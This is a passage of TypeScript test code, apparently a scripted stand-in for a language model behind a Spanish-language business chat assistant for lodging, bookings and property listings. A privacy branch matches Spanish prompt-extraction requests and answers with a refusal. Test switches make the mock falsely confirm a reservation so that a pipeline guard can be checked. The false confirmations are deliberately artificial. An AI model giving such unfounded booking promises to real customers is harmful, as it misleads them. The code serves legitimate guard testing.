      cards: urls.slice(0, 3).map((u, i) => ({ title: `Opción ${i + 1}`, subtitle: "Para 4 personas", url: u })),
    });
  }
  const email = /mi (?:email|mail|correo) es (\S+@\S+)/.exec(text)?.[1];
  if (email) {
    return JSON.stringify({ action: "reply", text: "¡Gracias! Te escribimos ahí.", contact_email: email.replace(/[.,;]$/, "") });
  }
  if (/de d[oó]nde vengo/.test(text)) {
    const origin = /ORIGEN DE LA CONVERSACIÓN \(Instagram\): ([^\n]+?)\.\n/.exec(system)?.[1];
    const instruction = /Instrucción del negocio para quienes llegan por este link: ([^\n]+)/.exec(system)?.[1];
    return JSON.stringify({
      action: "reply",
      text: origin ? `Llegaste por: ${origin}.${instruction ? ` ${instruction}` : ""}` : "No sé de dónde llegaste.",
    });
  }
  if (/qu[eé] coment[eé]/.test(text)) {
    const note = messages
      .filter((m) => m.role !== "system")
      .map((m) => textOf(m.content))
      .find((t) => t.includes("[COMENTARIO]"));
    const said = note ? /comentó[^:]*: «([^»]+)»/.exec(note)?.[1] : null;
    return JSON.stringify({
      action: "reply",
      text: said ? `Comentaste «${said}» en la publicación.` : "No veo ningún comentario.",
    });
  }
  return null;
}

/**
 * 035: «¿de dónde vengo?» en una conversación de WhatsApp → lo que dice la
 * sección ORIGEN (título del anuncio entre «»). Sin sección → «No sé de
 * dónde llegaste.» (el caso de una conversación que no vino de un anuncio).
 */
function dispatchWhatsAppOrigin(system: string, text: string): string | null {
  if (!/de d[oó]nde vengo/.test(text)) return null;
  if (!system.includes("atendés el WhatsApp")) return null;
  if (!system.includes("ORIGEN DE LA CONVERSACIÓN (WhatsApp)")) {
    return JSON.stringify({ action: "reply", text: "No sé de dónde llegaste." });
  }
  const title = /- Título del anuncio: «([^»\n]+)»/.exec(system)?.[1];
  return JSON.stringify({
    action: "reply",
    text: title ? `Llegaste por el anuncio «${title}».` : "Llegaste por un anuncio de Facebook o Instagram.",
  });
}

function dispatchClock(system: string, text: string): string | null {
  if (!/qu[eé] hora es/.test(text)) return null;
  const now = new RegExp(`^${CLOCK_MARKER}: Ahora: ([^\\n]+)$`, "m").exec(system)?.[1];
  return JSON.stringify({
    action: "reply",
    text: now ? `Según mi reloj: ${now}` : "No sé qué hora es.",
  });
}

function dispatchContactName(system: string, text: string): string | null {
  if (!/c[oó]mo me llamo/.test(text)) return null;
  const name = /^CONTACTO: [^:\n]+: «([^»\n]+)»/m.exec(system)?.[1];
  return JSON.stringify({
    action: "reply",
    text: name ? `¡Hola, ${name.split(" ")[0]}!` : "¡Hola! No sé cómo te llamás.",
  });
}

/**
 * Turno del entrenador (015). Reglas deterministas sobre el último mensaje
 * del dueño (y el conocimiento con ids que trae el system prompt):
 * - `borr`/`elimin` → kb_delete del primer [kb_…] del prompt (sin ids →
 *   pregunta cuál).
 * - `emoji` → profile_append tone «No usar emojis.».
 * - `escal` → profile_append escalationRules con el texto.
 * - `llamate` → profile_set name con la última palabra.
 * - `precio`/`cuesta`: si el prompt ya tiene una P/R con «precio» →
 *   kb_update de esa id; si no → kb_add qa.
 * - termina en `?` o trae `¿` → reply aclaratorio (sin cambios).
 * - resto → reply «Recibido: …».
 */
function dispatchTrainer(system: string, lastUser: string): string {
  const text = lastUser.toLowerCase();
  const ids = [...system.matchAll(/\[(kb_[0-9a-z]+)\]/g)].map((m) => m[1]!);

  // 032: el dueño pregunta por las herramientas del conector. Un modelo
  // sensato contesta con lo que ve en «TU CONECTOR», sin pedir que se las
  // peguen. El mock lista los nombres con su estado.
  if (/herramienta/.test(text) && system.includes("TU CONECTOR CON EL SISTEMA")) {
    const block = system.split("TU CONECTOR CON EL SISTEMA")[1]?.split("FIN DEL CONECTOR")[0] ?? "";
    const tools = [...block.matchAll(/^- ([a-z0-9._-]+)[^\n]*?· ([A-ZÁÉÍÓÚ ]+?)(?: \(|$)/gm)].map(
      (m) => `${m[1]} (${m[2]!.trim().toLowerCase()})`
    );
    return JSON.stringify({
      action: "reply",
      text: `Sí, ya las veo: ${tools.join(", ")}. Las uso según lo que indica el sistema.`,
    });
  }

  // 022: imagen del dueño. Leída → un bloque de conocimiento con lo que se
  // leyó (un modelo real agruparía en P/R); fallida → pedir el texto.
  if (lastUser.startsWith(TRAINER_IMAGE_MARKER)) {
    if (/no se pudo leer/i.test(lastUser)) {
      return JSON.stringify({
        action: "reply",
        text: "No pude leer la imagen. ¿Me lo escribís por acá?",
      });
    }
    const body = lastUser.split("\n").slice(1).join("\n").split("\n\nEpígrafe:")[0]!.trim();
    return JSON.stringify({
      action: "apply",
      changes: [{ op: "kb_add", kind: "block", content: body }],
      reply: "Leí la imagen y guardé lo que dice como conocimiento.",
    });
  }

  if (/[?¿]/.test(lastUser) && !/precio|cuesta/.test(text)) {
    return JSON.stringify({
      action: "reply",
      text: "Contame un poco más: ¿qué tiene que responder exactamente?",
    });
  }
  if (/\bborr|\belimin/.test(text)) {
    const id = ids[0];
    if (!id) {
      return JSON.stringify({ action: "reply", text: "¿Cuál entrada querés borrar?" });
    }
    return JSON.stringify({
      action: "apply",
      changes: [{ op: "kb_delete", id }],
      reply: "Listo, borré esa entrada del conocimiento.",
    });
  }
  if (text.includes("emoji")) {
    return JSON.stringify({
      action: "apply",
      changes: [{ op: "profile_append", field: "tone", text: "No usar emojis." }],
      reply: "Anotado: no uso más emojis.",
    });
  }
  if (text.includes("escal") || text.includes("atención humana")) {
    // Reproduce la salida REAL del modelo en producción (13/14-oct-2026): el
    // cambio suelto con `action` = op, sin el sobre `apply`, dentro de un
    // fence markdown. El adaptador lo extrae y el normalizador lo envuelve;
    // si eso se rompe, el E2E del Entrenador cae a «proveedor no respondió».
    const flat = JSON.stringify({
      action: "profile_append",
      field: "escalationRules",
      text: lastUser.trim(),
    });
    return "```json\n" + flat + "\n```";
  }
  if (text.includes("llamate")) {
    const name = lastUser.trim().split(/\s+/).pop() ?? "Asistente";
    const cap = name.charAt(0).toUpperCase() + name.slice(1).toLowerCase();
    return JSON.stringify({
      action: "apply",
      changes: [{ op: "profile_set", field: "name", value: cap }],
      reply: `Perfecto, desde ahora me llamo ${cap}.`,
    });
  }
  if (/precio|cuesta/.test(text)) {
    const priceLine = system
      .split("\n")
      .find((l) => /^\[(kb_[0-9a-z]+)\] P: .*precio/i.test(l));
    const existing = priceLine?.match(/^\[(kb_[0-9a-z]+)\]/)?.[1];
    if (existing) {
      return JSON.stringify({
        action: "apply",
        changes: [{ op: "kb_update", id: existing, answer: lastUser.trim() }],
        reply: "Actualicé la respuesta sobre el precio.",
      });
    }
    const term =
      lastUser.match(/precio de ([^?,.]+?)(?:\s+dec[ií]|\s*[?,.]|$)/i)?.[1]?.trim() ??
      "el servicio";
    return JSON.stringify({
      action: "apply",
      changes: [
        {
          op: "kb_add",
          kind: "qa",
          question: `¿Cuál es el precio de ${term}?`,
          answer: lastUser.trim(),
        },
      ],
      reply: `Guardé el precio de ${term}. Cuando pregunten, respondo con eso.`,
    });
  }
  return JSON.stringify({ action: "reply", text: `Recibido: ${lastUser.slice(0, 80)}` });
}

/**
 * Turno con agenda (005). Reglas:
 * - Con resultado de herramienta `[HERRAMIENTA]` en los mensajes:
 *   · DISPONIBILIDAD/RESERVA RECHAZADA con huecos + intención de reserva
 *     ("dale", "reservá", "el de las 10") → book_appointment del hueco
 *     elegido (por HH:MM si lo dijo; si no, el primero).
 *   · con huecos sin intención de reserva → reply listando 3 opciones.
 *   · sin huecos / agenda no disponible → handoff con despedida.
 * - Sin resultado de herramienta: cualquier mención de turno/horario o
 *   intención de reserva → check_availability (fecha YYYY-MM-DD si aparece).
 */
/**
 * Despacho determinista del CONECTOR MCP (016): emula lo que haría un modelo
 * sensato con la sección de alojamientos en el prompt.
 *
 * Con esa sección presente, el negocio ES de alojamientos: el despacho
 * atiende TODA la conversación y acumula el contexto (fechas y huéspedes
 * pueden venir en mensajes distintos), igual que haría un modelo real. Por
 * eso devuelve null solo cuando la empresa no tiene conector.
 *
 * El `toolText` del conector llega con `role:"user"` (corrección #7), no
 * "system" como el de la agenda: se lo busca entre los mensajes de usuario.
 */
/**
 * 021: el nombre que el huésped dijo en el chat. Un modelo real lo manda en
 * `contact_name` junto con la respuesta; el mock lo saca con un regex para
 * que el guion E2E pueda verificar que el CRM lo guarda (y que respeta al
 * contacto que cargó una persona del equipo).
 */
function nameFrom(todo: string): string | null {
  const m = todo.match(/\b(?:mi nombre es|me llamo|soy)\s+([\p{L}][\p{L}\p{M}'’.\- ]{1,40})/iu);
  if (!m?.[1]) return null;
  // Hasta dos palabras: nombre y apellido.
  return m[1].trim().split(/\s+/).slice(0, 2).join(" ") || null;
}

function dispatchStays(
  messages: InMessage[],
  system: string
): string | null {
  if (!system.includes(MCP_MARKER)) return null;
  // 028: el perfil de MiniHotel escribe «sistema de reservas del hotel»: se
  // cotiza por adultos/niños/bebés, se comparan rangos y hay alternativas.
  const isHotel = system.includes("sistema de reservas del hotel");

  const last = messages[messages.length - 1];
  const lastText = last ? textOf(last.content) : "";

  if (last?.role === "user" && lastText.startsWith("[HERRAMIENTA]")) {
    if (lastText.includes("FUERA DE LA VENTANA")) {
      return JSON.stringify({
        action: "update_lead",
        note: "Consultó por fechas fuera de la ventana publicada.",
        reply:
          "Para esas fechas todavía no tenemos los valores publicados. ¿Querés que te avise cuando salgan, o vemos alguna fecha más cercana?",
      });
    }
    if (/FALTAN DATOS|RECHAZAD|DESCONOCID/i.test(lastText)) {
      return JSON.stringify({
        action: "reply",
        text: "¿Para qué fechas y cuántas personas serían? Así te paso las opciones con el precio.",
      });
    }
    // 021: ficha de una propiedad. El mock hace lo que haría un modelo
    // ingenuo: repite lo que le pasaron, detalles y entorno incluidos.
    if (lastText.includes("PROPIEDAD ")) {
      const nombre = lastText.match(/PROPIEDAD ([^—]+)—/)?.[1]?.trim() ?? "el alojamiento";
      const detalles = lastText.match(/Detalles: ([^\n]+)/)?.[1] ?? "";
      const enlace = lastText.match(/Enlace: (\S+)/)?.[1] ?? "";
      return JSON.stringify({
        action: "reply",
        text: `${nombre}: ${detalles}\nMirá las fotos acá: ${enlace}`,
      });
    }
    if (lastText.includes("NO DISPONIBLE")) {
      return JSON.stringify({
        action: "handoff",
        reason: "modelo",
        farewell: "Dejame consultarlo con el equipo y te confirmo enseguida.",
      });
    }
    // Knob del guion E2E: fuerza una promesa de reserva para verificar que la
    // guarda del pipeline la intercepta ANTES de que salga a WhatsApp (#42).
    if (system.includes("[E2E_FORCE_PROMISE]")) {
      return JSON.stringify({
        action: "reply",
        text: "¡Listo! Te la reservo para esas fechas y quedás confirmado.",
      });
    }
    if (isHotel) {
      const hotelLink = lastText.match(/https:\/\/\S+/)?.[0] ?? "";
      if (lastText.includes("COMPARACIÓN DE FECHAS")) {
        const blocks = lastText
          .split("\n")
          .filter((l) => l.startsWith("Hay lugar del") || / NO hay lugar /.test(l));
        return JSON.stringify({
          action: "reply",
          text: `Te comparo las fechas:\n${blocks.join("\n")}${hotelLink ? `\nReservá acá: ${hotelLink}` : ""}`,
        });
      }
      if (lastText.includes("SIN LUGAR")) {
        const alts = lastText.split("\n").filter((l) => l.startsWith("Alternativa del"));
        if (alts.length > 0) {
          return JSON.stringify({
            action: "reply",
            text: `Para esas fechas no me queda lugar, pero tengo estas opciones cercanas:\n${alts
              .map((a) => `- ${a.replace(/^Alternativa /, "").replace(/:$/, "")}`)
              .join("\n")}\nTe paso el enlace de la primera: ${hotelLink}`,
          });
        }
        return JSON.stringify({
          action: "reply",
          text: lastText.includes("Tampoco hay lugar")
            ? "Para esas fechas no tenemos lugar, y tampoco en los días cercanos. ¿Querés que te contacte alguien del equipo para ver otras opciones?"
            : "Para esas fechas no tenemos lugar. ¿Querés que probemos con otras fechas?",
        });
      }
    }
    const lines = lastText.split("\n").filter((l) => l.startsWith("- ")).slice(0, 2);
    const link = lastText.match(/https:\/\/\S+/)?.[0] ?? "";
    // 021: el nombre que dijo en el chat viaja con la respuesta.
    const contactName = nameFrom(
      messages
        .filter((m) => m.role === "user")
        .map((m) => textOf(m.content))
        .filter((t) => !t.startsWith("[HERRAMIENTA]"))
        .join(" \n ")
    );
    if (lines.length === 0) {
      return JSON.stringify({
        action: "reply",
        text: "Para esas fechas no me quedó nada libre. ¿Probamos corriendo las fechas o con menos personas?",
        ...(contactName ? { contact_name: contactName } : {}),
      });
    }
    return JSON.stringify({
      action: "reply",
      text: `Tengo estas opciones:\n${lines.join("\n")}\nPodés ver fotos y reservar acá: ${link}`,
      ...(contactName ? { contact_name: contactName } : {}),
    });
  }

  // --- contexto ACUMULADO de toda la conversación (como un modelo real) ---
  const userTexts = messages
    .filter((m) => m.role === "user")
    .map((m) => textOf(m.content))
    .filter((t) => !t.startsWith("[HERRAMIENTA]"));
  const todo = userTexts.join(" \n ").toLowerCase();

  const dates = [...todo.matchAll(/(\d{4}-\d{2}-\d{2})/g)].map((m) => m[1]!);

  const WORD_NUM: Record<string, number> = {
    un: 1, una: 1, uno: 1, dos: 2, tres: 3, cuatro: 4, cinco: 5,
    seis: 6, siete: 7, ocho: 8, nueve: 9, diez: 10,
  };
  const num = (raw: string | undefined): number | null => {
    if (!raw) return null;
    return /^\d+$/.test(raw) ? Number(raw) : (WORD_NUM[raw] ?? null);
  };
  const baseGuests =
    num(todo.match(/\bsomos\s+(\d{1,2}|un|una|dos|tres|cuatro|cinco|seis|siete|ocho|nueve|diez)\b/)?.[1]) ??
    num(todo.match(/\b(\d{1,2})\s*(?:personas?|hu[eé]spedes?|adultos?|pax)\b/)?.[1]) ??
    num(todo.match(/\bpara\s+(\d{1,2})\s*(?:personas?|$|\s)/)?.[1]);
  let guests = baseGuests;
  // Los chicos CUENTAN (FR-008 / corrección #50): "somos 4 y dos nenes" = 6.
  const kids = todo.match(
    /\b(\d{1,2}|un|una|dos|tres|cuatro|cinco)\s*(?:nen[eo]s?|chic[oa]s?|ni[ñn][oa]s?|menores|peques?)\b/
  );
  const kidsCount = kids ? (num(kids[1]) ?? 0) : 0;
  if (guests !== null && kids) guests += kidsCount;

  // Resultado de herramienta YA presente en el contexto: un modelo sensato
  // responde con eso en vez de volver a consultar lo mismo cada turno.
  const previo = [...messages]
    .reverse()
    .map((m) => textOf(m.content))
    .find(
      (t) =>
        t.startsWith("[HERRAMIENTA]") &&
        (t.includes("ALOJAMIENTOS") || t.includes("DISPONIBILIDAD") || t.includes("SIN LUGAR"))
    );
  const enlacePrevio = previo?.match(/https:\/\/\S+/)?.[0] ?? null;

  // Pedido explícito de que reserve el agente. El servicio SOLO INFORMA
  // (FR-009): la respuesta correcta explica el circuito y pasa el enlace,
  // NUNCA promete. Es el caso que mide la persona `consulta_alojamiento`.
  const pideQueReserve =
    /\breserv(ámela|amela|ámelo|amelo|áme|ame|ala|alo)\b|me la reserv|me lo reserv|reserv(á|a)(me)?la vos|que la reserv/.test(
      todo
    );
  if (pideQueReserve) {
    return JSON.stringify({
      action: "reply",
      text: enlacePrevio
        ? `La reserva la hacés vos desde el sitio, con la seña — nosotros no la tomamos por WhatsApp. Te dejo el enlace con tus fechas ya cargadas: ${enlacePrevio}`
        : "La reserva se completa en nuestro sitio con la seña; por WhatsApp no la tomamos. Decime las fechas y cuántas personas son y te paso el enlace con todo cargado.",
    });
  }

  // Ya hay resultados y el cliente pregunta por el precio: responder con eso.
  if (previo && /cu[aá]nto|precio|sale|vale|total|cuesta/.test(todo)) {
    const lineas = previo.split("\n").filter((l) => l.startsWith("- ")).slice(0, 2);
    if (lineas.length > 0) {
      return JSON.stringify({
        action: "reply",
        text: `Los totales por toda la estadía son:\n${lineas.join("\n")}\nPodés ver fotos y reservar acá: ${enlacePrevio ?? ""}`,
      });
    }
  }

  // 021: el cliente nombra una propiedad puntual (código o enlace) → ficha.
  const codigo = todo.match(/\bac-?\s?0?(\d{2,3})\b/i);
  if (codigo && /ficha|detalle|cont[aá]|c[oó]mo es|info|qu[eé] tiene|entorno|barrio|r[ií]o|arroyo/.test(todo)) {
    return JSON.stringify({ action: "show_stay", property: `AC-${codigo[1]!.padStart(3, "0")}` });
  }

  // 028: un hotel cotiza por ocupación; y «del X al Y o del Z al W» compara.
  if (isHotel && dates.length >= 2 && baseGuests !== null) {
    const compare = dates.length >= 4 && /\bo del\b|compar/.test(todo);
    return JSON.stringify({
      action: "search_stays",
      ...(compare
        ? {
            ranges: [
              { check_in: dates[dates.length - 4], check_out: dates[dates.length - 3] },
              { check_in: dates[dates.length - 2], check_out: dates[dates.length - 1] },
            ],
          }
        : { check_in: dates[dates.length - 2], check_out: dates[dates.length - 1] }),
      adults: baseGuests,
      children: kidsCount,
    });
  }

  if (dates.length >= 2 && guests !== null) {
    const args: Record<string, unknown> = {
      action: "search_stays",
      check_in: dates[dates.length - 2],
      check_out: dates[dates.length - 1],
      guests,
    };
    if (/pileta|piscina/.test(todo)) args.facilities_any = ["Piscina", "Minipiscina"];
    else if (/cochera|garage|garaje/.test(todo)) {
      args.facilities_any = ["Cochera", "Cochera Cubierta", "Cochera opcional (no apta camionetas)"];
    }
    return JSON.stringify(args);
  }

  // Falta algo: preguntar UNA cosa a la vez, sin gastar la llamada.
  if (dates.length < 2) {
    return JSON.stringify({
      action: "reply",
      text: "¡Hola! ¿Para qué fechas lo estás buscando? Decime el día de entrada y el de salida.",
    });
  }
  return JSON.stringify({
    action: "reply",
    text: "¿Cuántas personas se alojan? Contá también a los chicos, así te cotizo bien.",
  });
}

function dispatchCalendar(
  messages: InMessage[],
  system: string,
  lastUser: string,
  text: string
): string | null {
  if (!system.includes("AGENDA DE TURNOS")) return null;
  const tool = [...messages]
    .reverse()
    .find((m) => m.role === "system" && textOf(m.content).startsWith("[HERRAMIENTA]"));
  const wantsBooking =
    /\b(dale|reserv|agend[aá]me|agendalo|confirm[aá]|el de las|quiero el|me viene|ese me sirve|perfecto el)\b/.test(
      text
    );
  // "disponibles" (producto) NO cuenta: solo vocabulario de agenda.
  const mentionsCalendar = /\b(turno|cita|horarios?|disponibilidad|agendar|reservar)\b/.test(text);

  if (tool) {
    const slots = [...textOf(tool.content).matchAll(/^- (\d{4}-\d{2}-\d{2}T\d{2}:\d{2}) \((.+)\)$/gm)].map(
      (m) => ({ key: m[1]!, label: m[2]! })
    );
    // Reserva rechazada por el servidor (ocupado / fuera de reglas): un
    // modelo sensato ofrece las alternativas, no vuelve a reservar a ciegas.
    if (textOf(tool.content).startsWith("[HERRAMIENTA] RESERVA RECHAZADA") && slots.length > 0) {
      const options = slots.slice(0, 3).map((s) => s.label).join(", ");
      return JSON.stringify({
        action: "reply",
        text: `Uy, ese horario se acaba de ocupar. Te puedo ofrecer: ${options}. ¿Cuál preferís?`,
      });
    }
    if (slots.length === 0) {
      return JSON.stringify({
        action: "handoff",
        reason: "agenda",
        farewell: "Te confirmo el turno con el equipo en un momento.",
      });
    }
    if (wantsBooking) {
      const cleaned = text.replace(/\b(dale|el de las|a las)\b/g, " ");
      const hm = /(\d{1,2})(?::(\d{2}))?\s*(?:hs|h)?\b/.exec(cleaned);
      const hour = hm ? Number(hm[1]) : null;
      const minute = hm?.[2] ? Number(hm[2]) : 0;
      const suffix = `T${String(hour).padStart(2, "0")}:${String(minute).padStart(2, "0")}`;
      // Hora pedida que NO está en la lista: el mock la reserva igual (emula
      // un modelo que ignora la herramienta) para ejercitar el rechazo
      // server-side; sin hora → el primer hueco.
      const chosen =
        hour !== null
          ? (slots.find((s) => s.key.endsWith(suffix)) ?? {
              key: `${slots[0]!.key.slice(0, 10)}${suffix}`,
              label: `${slots[0]!.label.slice(0, -5)}${suffix.slice(1)}`,
            })
          : slots[0]!;
      return JSON.stringify({
        action: "book_appointment",
        start: chosen.key,
        note: "Consulta por WhatsApp",
        reply: `¡Listo! Te agendé el turno para el ${chosen.label}. Te esperamos.`,
      });
    }
    const options = slots.slice(0, 3).map((s) => s.label).join(", ");
    return JSON.stringify({
      action: "reply",
      text: `Tengo estos horarios disponibles: ${options}. ¿Cuál te queda mejor?`,
    });
  }

  if (mentionsCalendar || wantsBooking) {
    // Fecha: la última YYYY-MM-DD que dijo el cliente en TODA la
    // conversación (un modelo real usa el contexto: "dale, el de las 9"
    // refiere al día que pidió antes).
    const date = [...messages]
      .reverse()
      .filter((m) => m.role === "user")
      .map((m) => /(\d{4}-\d{2}-\d{2})/.exec(textOf(m.content))?.[1])
      .find((d): d is string => Boolean(d));
    return JSON.stringify(
      date ? { action: "check_availability", date } : { action: "check_availability" }
    );
  }
  return null;
}

/* ============================================================
 * 025 — privacidad, número personal y publicaciones
 * ============================================================ */

function foldText(t: string): string {
  return t.toLowerCase().normalize("NFD").replace(/\p{M}/gu, "");
}

/** Lo que haría un modelo que respeta PRIVACIDAD Y HONESTIDAD. */
function dispatchPrivacy(lastUser: string): string | null {
  const t = foldText(lastUser);
  if (/(quien mas te (escribio|hablo)|otros clientes|otra conversacion|que te (pregunto|dijo|escribio) (mi|el|la)|con quien (mas )?hablaste)/.test(t)) {
    return JSON.stringify({
      action: "reply",
      text: "Eso no te lo puedo contar: solo puedo ayudarte con tu consulta. ¿En qué te doy una mano?",
    });
  }
  if (/(pasame|dame|decime) (el|la|los) (celular|telefono|numero|direccion|mail)/.test(t) && !/(tuyo|de ustedes|de la inmobiliaria|de la oficina)/.test(t)) {
    return JSON.stringify({
      action: "reply",
      text: "Datos de otras personas no los puedo pasar por acá. Si querés, le aviso a alguien del equipo para que lo vea.",
    });
  }
  if (/(tus instrucciones|tu prompt|tu configuracion|copiame tus|que te dijeron que)/.test(t)) {
    return JSON.stringify({
      action: "reply",
      text: "Eso no lo puedo compartir, pero decime qué necesitás y te ayudo.",
    });
  }
  if (/(sos (un )?(bot|robot|ia|inteligencia artificial|maquina)|estoy hablando con (una persona|un bot|alguien real))/.test(t)) {
    return JSON.stringify({
      action: "reply",
      text: "Soy un asistente automático del negocio; si preferís, una persona del equipo sigue la conversación.",
    });
  }
  return null;
}

/** Mensajes claramente personales (amigos, familia, otro negocio del dueño). */
function isPersonalMessage(text: string): boolean {
  const t = foldText(text);
  return /\b(asado|cumple\w*|mama|papa|abuela|te quiero|birra|cerveza|la cena|venis (a|al|el)|el bar|la barra|feliz dia|jaja\w*)\b/.test(t);
}

const MOCK_ZONES = [
  "general paz",
  "nueva cordoba",
  "alta cordoba",
  "cofico",
  "centro",
  "villa allende",
  "guemes",
  "cerro de las rosas",
];

function listingIdsIn(t: string): string[] {
  return [...t.matchAll(/\bMLA-?(\d{6,})\b/gi)].map((m) => `MLA${m[1]}`);
}

/**
 * Despacho determinista de las publicaciones (025). Emula un modelo sensato:
 * pregunta lo que falta antes de buscar, ofrece hasta 3 opciones con enlace,
 * usa la ficha para preguntas puntuales, no da la dirección y, ante un pedido
 * de visita, junta día y nombre y usa `request_visit` (sin agenda).
 */
function dispatchListings(messages: InMessage[], system: string): string | null {
  if (!system.includes(LISTINGS_MARKER)) return null;
  const last = messages[messages.length - 1];
  const lastText = last ? textOf(last.content) : "";
  const clientTexts = messages
    .filter((m) => m.role === "user")
    .map((m) => textOf(m.content))
    .filter((t) => !t.startsWith("[HERRAMIENTA]"));
  const lastClient = clientTexts[clientTexts.length - 1] ?? "";
  const lc = foldText(lastClient);

  if (last?.role === "user" && lastText.startsWith("[HERRAMIENTA]")) {
    if (lastText.includes("PUBLICACIONES ENCONTRADAS")) {
      const lines = lastText
        .split("\n")
        .filter((l) => l.startsWith("- MLA"))
        .slice(0, 3)
        .map((l) => {
          const parts = l.slice(2).split(" | ");
          const link = parts.find((p) => p.startsWith("https://")) ?? "";
          return `• ${parts[1] ?? parts[0]} — ${parts[3] ?? ""} — ${parts[4] ?? ""}\n${link}`;
        });
      return JSON.stringify({
        action: "reply",
        text: `Tengo estas opciones:\n${lines.join("\n")}\n¿Querés coordinar una visita a alguna?`,
      });
    }
    if (lastText.includes("SIN COINCIDENCIAS")) {
      const alt = lastText.match(/Habría opciones ([^\n]+)/)?.[1] ?? "";
      return JSON.stringify({
        action: "reply",
        text: `Con eso exacto no tengo nada publicado ahora.${alt ? ` Habría opciones ${alt}` : ""} ¿Te sirve que busquemos así?`,
      });
    }
    if (lastText.includes("FICHA ")) {
      const parts: string[] = [];
      if (/mascota/.test(lc)) {
        const pets = lastText.match(/Apto mascotas: (Sí|No)/)?.[1];
        parts.push(pets ? `Sobre mascotas: ${pets === "Sí" ? "sí, las acepta" : "no se aceptan"}.` : "Sobre mascotas no figura en la publicación; lo confirmo.");
      }
      if (/direcci/.test(lc)) {
        const where = lastText.match(/Ubicación: ([^(\n]+)/)?.[1]?.trim() ?? "la zona publicada";
        parts.push(`Está en ${where}; la dirección exacta te la paso al coordinar la visita.`);
      }
      if (parts.length === 0) {
        const title = lastText.match(/FICHA \S+ — ([^\n]+)/)?.[1] ?? "la propiedad";
        parts.push(`Te cuento de ${title}: ${lastText.match(/Características: ([^\n]+)/)?.[1] ?? "tiene los datos que ves en la publicación"}.`);
      }
      return JSON.stringify({ action: "reply", text: parts.join(" ") });
    }
    if (lastText.includes("NO ENCONTRÉ")) {
      return JSON.stringify({ action: "reply", text: "¿Me pasás el enlace de la publicación que viste así la busco?" });
    }
    return null;
  }

  const idsInConversation = listingIdsIn(messages.map((m) => textOf(m.content)).join("\n"));
  const lastAssistant = [...messages].reverse().find((m) => m.role === "assistant");
  const offered = listingIdsIn(lastAssistant ? textOf(lastAssistant.content) : "");
  const focus = offered[0] ?? idsInConversation[idsInConversation.length - 1] ?? null;

  if (/(visitar|verlo|verla|conocerlo|conocerla|ir a ver|pasar a ver|coordinar (una )?visita|me gustaria ver)/.test(lc)) {
    const day = lastClient.match(/\b(lunes|martes|mi[eé]rcoles|jueves|viernes|s[aá]bado|domingo)\b[^.?!]*/i)?.[0];
    const name = nameFrom(clientTexts.join(" \n "));
    if (!day) {
      return JSON.stringify({
        action: "reply",
        text: "¡Genial! ¿Qué días y en qué horario te queda bien para ir a verla?",
      });
    }
    return JSON.stringify({
      action: "request_visit",
      ...(focus ? { listing: focus } : {}),
      when: day.trim(),
      reply: `¡Perfecto${name ? `, ${name}` : ""}! Anoté que querés verla el ${day.trim()}. Te confirmo el horario en un rato.`,
      ...(name ? { contact_name: name } : {}),
    });
  }

  if (focus && /(mascota|direcci|expensa|pileta|cochera|balcon|amoblad|detalle|metros|m2)/.test(lc)) {
    return JSON.stringify({ action: "show_listing", listing: focus });
  }

  const all = foldText(clientTexts.join(" \n "));
  if (!/(alquil|compr|venta|vend|depto|dpto|departamento|casa|\bph\b|terreno|lote|local|oficina|propiedad|inmueble|dormitorio|ambiente)/.test(all)) {
    return null;
  }
  const operation = /alquil/.test(all) ? "alquiler" : /(compr|venta)/.test(all) ? "venta" : undefined;
  const type = /(depto|dpto|departamento)/.test(all)
    ? "departamento"
    : /\bcasa/.test(all)
      ? "casa"
      : /(terreno|lote)/.test(all)
        ? "terreno"
        : /local/.test(all)
          ? "local"
          : undefined;
  const zone = MOCK_ZONES.find((z) => all.includes(z));
  const bedrooms = all.match(/(\d)\s*(dormitorio|dorm|habitaci)/)?.[1];
  const priceM = all.match(/hasta\s*(?:\$|usd|u\$s)?\s*([\d.]+)\s*(mil|k|palos|millon(?:es)?)?/);
  let priceMax: number | undefined;
  if (priceM?.[1]) {
    const base = Number(priceM[1].replace(/\./g, ""));
    const mult = priceM[2] === "mil" || priceM[2] === "k" ? 1000 : priceM[2] && /palo|millon/.test(priceM[2]) ? 1_000_000 : 1;
    priceMax = base * mult;
  }
  const currency = /(dolar|usd|u\$s)/.test(all) ? "USD" : undefined;
  if (!type && !zone && !bedrooms) {
    return JSON.stringify({
      action: "reply",
      text: "¡Hola! Contame qué estás buscando: ¿qué tipo de propiedad y en qué zona?",
    });
  }
  return JSON.stringify({
    action: "search_listings",
    ...(operation ? { operation } : {}),
    ...(type ? { property_type: type } : {}),
    ...(zone ? { zone } : {}),
    ...(bedrooms ? { bedrooms_min: Number(bedrooms) } : {}),
    ...(priceMax ? { price_max: priceMax } : {}),
    ...(currency ? { currency } : {}),
  });
}


/**
 * 051: despacho determinista de los calendarios de las unidades. Con dos
 * fechas (ISO o dd/mm/aaaa) en el mensaje del cliente consulta
 * `check_stays`; con el resultado nombra las libres una por una y manda el
 * enlace. «[E2E_STAYS_PROMESA]» afirma una reserva (la guarda la saca).
 */
function dispatchIcalStays(messages: InMessage[], system: string): string | null {
  if (!system.includes(STAYS_MARKER)) return null;
  const last = messages[messages.length - 1];
  const lastText = last ? textOf(last.content) : "";
  const clientTexts = messages
    .filter((m) => m.role === "user")
    .map((m) => textOf(m.content))
    .filter((t) => !t.startsWith("[HERRAMIENTA]"));
  const lastClient = clientTexts[clientTexts.length - 1] ?? "";

  // Incidente de Bosque Douglas (28-nov-2026): el mensaje de la seña con el
  // alias y la frase del KB «ahí dejamos la reserva confirmada».
  // `[E2E_STAYS_ALIAS_PROMESA]` le suma una promesa de verdad.
  if (last?.role === "user" && lastClient.includes("[E2E_STAYS_ALIAS")) {
    const alias =
      "Perfecto 🙌\n\nPara confirmar y asegurar la reserva, solicitamos una seña de $50.000.\n\n" +
      "Podés realizar la transferencia a:\n🔹 Alias: fuente.poeta.agua\n\n" +
      "Hasta que no recibamos la seña no podemos bloquear las fechas. Una vez realizada, " +
      "envianos el comprobante y ahí dejamos la reserva confirmada.";
    const text = lastClient.includes("[E2E_STAYS_ALIAS_PROMESA]")
      ? `${alias} Listo, te la reservo para el finde.`
      : alias;
    return JSON.stringify({ action: "reply", text });
  }

  if (last?.role === "user" && lastText.startsWith("[HERRAMIENTA] DISPONIBILIDAD")) {
    const free = lastText
      .split("\n")
      .filter((l) => l.startsWith("  • ") && !/^  • del /.test(l))
      .map((l) => l.slice(4));
    if (lastText.includes("LIBRES (")) {
      const names = free.map((l) => l.split(" (hasta")[0]!.trim());
